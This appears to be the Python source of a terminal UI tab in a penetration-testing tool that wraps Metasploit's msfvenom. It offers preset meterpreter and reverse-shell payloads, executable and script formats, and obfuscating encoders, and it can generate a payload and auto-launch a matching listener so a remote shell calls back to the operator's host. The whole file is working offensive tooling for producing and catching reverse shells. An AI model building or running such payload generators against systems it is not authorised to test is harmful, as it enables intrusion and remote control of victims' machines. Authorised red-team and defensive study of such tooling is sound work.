"""Payload Generator tab — msfvenom wrapper for quick payload generation."""

from __future__ import annotations

import os
import shlex
import shutil
import subprocess
import threading

from textual import work
from textual.app import ComposeResult
from textual.containers import Horizontal, Vertical
from textual.widgets import Button, Input, Label, RichLog, Select, Static

from metashell.config import resolve_binary
from metashell.msf_client import MsfClient
# Common payload/format/encoder presets
_PAYLOADS = [
    ("windows/meterpreter/reverse_tcp", "windows/meterpreter/reverse_tcp"),
    ("windows/x64/meterpreter/reverse_tcp", "windows/x64/meterpreter/reverse_tcp"),
    ("linux/x86/meterpreter/reverse_tcp", "linux/x86/meterpreter/reverse_tcp"),
    ("linux/x64/meterpreter/reverse_tcp", "linux/x64/meterpreter/reverse_tcp"),
    ("php/meterpreter/reverse_tcp", "php/meterpreter/reverse_tcp"),
    ("python/meterpreter/reverse_tcp", "python/meterpreter/reverse_tcp"),
    ("java/meterpreter/reverse_tcp", "java/meterpreter/reverse_tcp"),
    ("cmd/unix/reverse_bash", "cmd/unix/reverse_bash"),
    ("windows/shell_reverse_tcp", "windows/shell_reverse_tcp"),
    ("linux/x86/shell_reverse_tcp", "linux/x86/shell_reverse_tcp"),
]

_FORMATS = [
    ("exe", "exe"),
    ("elf", "elf"),
    ("raw", "raw"),
    ("python", "python"),
    ("ruby", "ruby"),
    ("c", "c"),
    ("js_le", "js_le"),
    ("php", "php"),
    ("asp", "asp"),
    ("aspx", "aspx"),
    ("war", "war"),
    ("jar", "jar"),
    ("psh", "psh"),
    ("vba", "vba"),
    ("bash", "bash"),
    ("powershell", "powershell"),
]

_ENCODERS = [
    ("(none)", "none"),
    ("x86/shikata_ga_nai", "x86/shikata_ga_nai"),
    ("x64/xor", "x64/xor"),
    ("x86/fnstenv_mov", "x86/fnstenv_mov"),
    ("cmd/powershell_base64", "cmd/powershell_base64"),
    ("php/base64", "php/base64"),
]


class PayloadsTab(Vertical):
    DEFAULT_CSS = (
        "PayloadsTab { height: 1fr; width: 1fr; } "
        "PayloadsTab #pay_form { height: auto; padding: 1; border-bottom: solid #1e1e1e; } "
        "PayloadsTab #pay_output { height: 1fr; } "
        "PayloadsTab .pay-row { height: auto; padding: 0 1 1 1; } "
        "PayloadsTab .pay-field { width: 1fr; } "
        "PayloadsTab #pay_status { width: 1fr; color: #666666; content-align: left middle; padding: 0 1; } "
    )

    def __init__(self, msf: MsfClient, **kwargs) -> None:
        super().__init__(**kwargs)
        self.msf = msf
        self._msfvenom = resolve_binary("msfvenom_path", "msfvenom")
        self._gen_lock = threading.Lock()

    def compose(self) -> ComposeResult:
        with Vertical(id="pay_form"):
            yield Horizontal(
                Label("  Payload Generator (msfvenom)", classes="ptitle"),
                classes="phead",
            )
            yield Horizontal(
                Label(" Payload:", classes="flbl"),
                Select(_PAYLOADS, value="windows/meterpreter/reverse_tcp", id="pay_payload"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" Format: ", classes="flbl"),
                Select(_FORMATS, value="exe", id="pay_format"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" Encoder:", classes="flbl"),
                Select(_ENCODERS, value="none", id="pay_encoder"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" LHOST:  ", classes="flbl"),
                Input(placeholder="e.g. 192.168.1.5 or tun0 IP", id="pay_lhost", classes="pay-field"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" LPORT:  ", classes="flbl"),
                Input(placeholder="e.g. 4444", id="pay_lport", classes="pay-field", value="4444"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" Output: ", classes="flbl"),
                Input(placeholder="output filename (e.g. shell.exe)", id="pay_outfile", classes="pay-field"),
                classes="pay-row",
            )
            yield Horizontal(
                Label(" Extra:  ", classes="flbl"),
                Input(placeholder="extra msfvenom flags (optional)", id="pay_extra", classes="pay-field"),
                classes="pay-row",
            )
            yield Horizontal(
                Button("Generate", id="pay_gen", variant="success"),
                Button("Generate & Listen", id="pay_gen_listen", variant="warning"),
                Button("Copy Command", id="pay_copy", variant="primary"),
                Button("Clear", id="pay_clear"),
                Static("", id="pay_status"),
                classes="pay-row",
            )
        yield RichLog(id="pay_output", highlight=True, markup=True, wrap=True)

    def on_mount(self) -> None:
        self.query_one("#pay_output", RichLog).clear()
        # Auto-detect LHOST
        self._detect_lhost()

    def refresh_binaries(self) -> None:
        self._msfvenom = resolve_binary("msfvenom_path", "msfvenom")
        try:
            self.query_one("#pay_output", RichLog).write(
                f"\n [dim]msfvenom path updated: {self._msfvenom}[/dim]"
            )
        except Exception:
            pass

    @work(thread=True)
    def _detect_lhost(self) -> None:
        """Try to auto fill LHOST from common network interfaces."""
        try:
            import socket
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            self.app.call_from_thread(
                lambda: setattr(self.query_one("#pay_lhost", Input), "value", ip)
                if not self.query_one("#pay_lhost", Input).value
                else None
            )
        except Exception:
            pass

    # ── build command ─────────────────────────────────────────────────────

    def _build_command(self) -> tuple[list[str], str]:
        """Build the msfvenom command from form values. Returns (argv, display_str)."""
        payload = self.query_one("#pay_payload", Select).value
        fmt = self.query_one("#pay_format", Select).value
        encoder = self.query_one("#pay_encoder", Select).value
        lhost = self.query_one("#pay_lhost", Input).value.strip()
        lport = self.query_one("#pay_lport", Input).value.strip()
        outfile = self.query_one("#pay_outfile", Input).value.strip()
        extra = self.query_one("#pay_extra", Input).value.strip()

        cmd = [self._msfvenom, "-p", str(payload), f"LHOST={lhost}", f"LPORT={lport}", "-f", str(fmt)]

        if encoder and encoder != "none":
            cmd.extend(["-e", str(encoder)])
        if outfile:
            cmd.extend(["-o", outfile])
        if extra:
            cmd.extend(shlex.split(extra))

        display = " ".join(shlex.quote(c) for c in cmd)
        return cmd, display

    # ── generate ──────────────────────────────────────────────────────────

    @work(thread=True)
    def _generate(self) -> None:
        with self._gen_lock:
            cmd, display = self._build_command()

            lhost = self.query_one("#pay_lhost", Input).value.strip()
            lport = self.query_one("#pay_lport", Input).value.strip()

            from metashell.validation import validate_lhost, validate_port

            lhost_err = validate_lhost(lhost) if lhost else "LHOST required"
            if lhost_err:
                self.app.call_from_thread(
                    lambda: self.query_one("#pay_status", Static).update(
                        f" [red]{lhost_err}[/red]"
                    )
                )
                return

            port_err = validate_port(lport)
            if port_err:
                self.app.call_from_thread(
                    lambda: self.query_one("#pay_status", Static).update(
                        f" [red]{port_err}[/red]"
                    )
                )
                return

            self.app.call_from_thread(self._append_output, f"\n [bold cyan]$[/bold cyan] {display}\n")
            self.app.call_from_thread(
                lambda: self.query_one("#pay_status", Static).update(
                    " [dim]Generating...[/dim]"
                )
            )

            try:
                result = subprocess.run(
                    cmd,
                    capture_output=True,
                    text=True,
                    timeout=120,
                )
                if result.returncode == 0:
                    out = result.stdout
                    if len(out) > 2000:
                        out = out[:2000] + "\n... (truncated)"
                    self.app.call_from_thread(
                        self._append_output,
                        f" [green]✓ Payload generated successfully[/green]\n{out}\n",
                    )
                    outfile = self.query_one("#pay_outfile", Input).value.strip()
                    if outfile and os.path.exists(outfile):
                        size = os.path.getsize(outfile)
                        self.app.call_from_thread(
                            self._append_output,
                            f" [dim]Output: {outfile} ({size} bytes)[/dim]\n",
                        )
                else:
                    err = result.stderr.strip()
                    self.app.call_from_thread(
                        self._append_output,
                        f" [red]✗ msfvenom error (exit {result.returncode}):[/red]\n {err}\n",
                    )
            except FileNotFoundError:
                self.app.call_from_thread(
                    self._append_output,
                    " [red]✗ msfvenom not found. Ensure Metasploit is installed and in PATH.[/red]\n",
                )
            except subprocess.TimeoutExpired:
                self.app.call_from_thread(
                    self._append_output,
                    " [red]✗ msfvenom timed out after 120 seconds.[/red]\n",
                )
            except Exception as exc:
                self.app.call_from_thread(
                    self._append_output,
                    f" [red]✗ Error: {exc}[/red]\n",
                )

            self.app.call_from_thread(
                lambda: self.query_one("#pay_status", Static).update("")
            )

    def _append_output(self, text: str) -> None:
        self.query_one("#pay_output", RichLog).write(text)

    # ── generate & listen ─────────────────────────────────────────────────

    @work(thread=True)
    def _generate_and_listen(self) -> None:
        """Generate payload then auto-launch a matching handler via listeners tab."""
        # Reuse _generate synchronously by calling its inner logic
        with self._gen_lock:
            cmd, display = self._build_command()

            lhost = self.query_one("#pay_lhost", Input).value.strip()
            lport = self.query_one("#pay_lport", Input).value.strip()
            payload = str(self.query_one("#pay_payload", Select).value)

            from metashell.validation import validate_lhost, validate_port
            lhost_err = validate_lhost(lhost) if lhost else "LHOST required"
            if lhost_err:
                self.app.call_from_thread(
                    lambda: self.query_one("#pay_status", Static).update(f" [red]{lhost_err}[/red]")
                )
                return
            port_err = validate_port(lport)
            if port_err:
                self.app.call_from_thread(
                    lambda: self.query_one("#pay_status", Static).update(f" [red]{port_err}[/red]")
                )
                return

            self.app.call_from_thread(self._append_output, f"\n [bold cyan]$[/bold cyan] {display}\n")
            self.app.call_from_thread(
                lambda: self.query_one("#pay_status", Static).update(" [dim]Generating...[/dim]")
            )

            try:
                result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
                if result.returncode == 0:
                    out = result.stdout
                    if len(out) > 2000:
                        out = out[:2000] + "\n... (truncated)"
                    self.app.call_from_thread(
                        self._append_output,
                        f" [green]✓ Payload generated[/green]\n{out}\n",
                    )
                else:
                    self.app.call_from_thread(
                        self._append_output,
                        f" [red]✗ msfvenom error (exit {result.returncode}):[/red]\n {result.stderr.strip()}\n",
                    )
                    self.app.call_from_thread(
                        lambda: self.query_one("#pay_status", Static).update("")
                    )
                    return
            except Exception as exc:
                self.app.call_from_thread(
                    self._append_output, f" [red]✗ Error: {exc}[/red]\n",
                )
                self.app.call_from_thread(
                    lambda: self.query_one("#pay_status", Static).update("")
                )
                return

        # Now launch a matching handler
        self.app.call_from_thread(
            self._append_output,
            f" [bold yellow]⟳ Launching handler: {payload} on {lhost}:{lport}[/bold yellow]\n",
        )
        self.app.call_from_thread(
            lambda: self.query_one("#pay_status", Static).update(" [dim]Starting handler...[/dim]")
        )

        try:
            from metashell.tabs.listeners import ListenersTab
            lsn = self.app.query_one(ListenersTab)
            self.app.call_from_thread(self._fill_listener, lsn, payload, lhost, lport)
        except Exception:
            self.app.call_from_thread(
                self._append_output,
                " [yellow]Could not auto-launch handler. Switch to Listeners tab manually.[/yellow]\n",
            )

        self.app.call_from_thread(
            lambda: self.query_one("#pay_status", Static).update("")
        )

    def _fill_listener(self, lsn, payload: str, lhost: str, lport: str) -> None:
        """Fill listener fields and auto-launch."""
        lsn.query_one("#lsn_payload", Input).value = payload
        lsn.query_one("#lsn_lhost", Input).value = lhost
        lsn.query_one("#lsn_lport", Input).value = lport
        lsn._launch_handler()

    # ── events ────────────────────────────────────────────────────────────

    def on_button_pressed(self, ev: Button.Pressed) -> None:
        bid = ev.button.id
        if bid == "pay_gen":
            self._generate()
        elif bid == "pay_gen_listen":
            self._generate_and_listen()
        elif bid == "pay_copy":
            _, display = self._build_command()
            try:
                proc = subprocess.run(
                    ["pbcopy"], input=display.encode(), check=True,
                )
                self.query_one("#pay_status", Static).update(" [green]Copied![/green]")
            except (FileNotFoundError, subprocess.CalledProcessError):
                self._append_output(f"\n [dim]Command:[/dim] {display}\n")
                self.query_one("#pay_status", Static).update(
                    " [yellow]pbcopy not available — command shown in output[/yellow]"
                )
        elif bid == "pay_clear":
            self.query_one("#pay_output", RichLog).clear()
